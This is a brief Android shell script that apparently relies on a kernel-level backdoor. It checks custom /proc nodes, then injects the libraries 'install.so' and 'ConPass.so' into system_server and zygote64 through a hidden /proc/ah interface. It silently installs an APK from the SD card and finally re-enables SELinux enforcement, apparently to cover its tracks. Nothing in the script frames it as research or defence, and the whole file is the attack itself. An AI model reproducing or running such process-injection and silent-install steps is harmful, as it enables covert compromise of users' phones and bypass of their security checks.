#!/system/bin/sh
ls /proc/ssh/permissive_global
ls /proc/ssh/uid_$$_0
PS=$(pidof system_server)
PZ=$(pidof zygote64)
echo "hook /data/admin/lib64/install.so $PS" > /proc/ah
echo "hook /data/admin/lib64/ConPass.so $PZ" > /proc/ah
pm install /sdcard/temp/app-release.apk
echo "enforce global" > /proc/selset
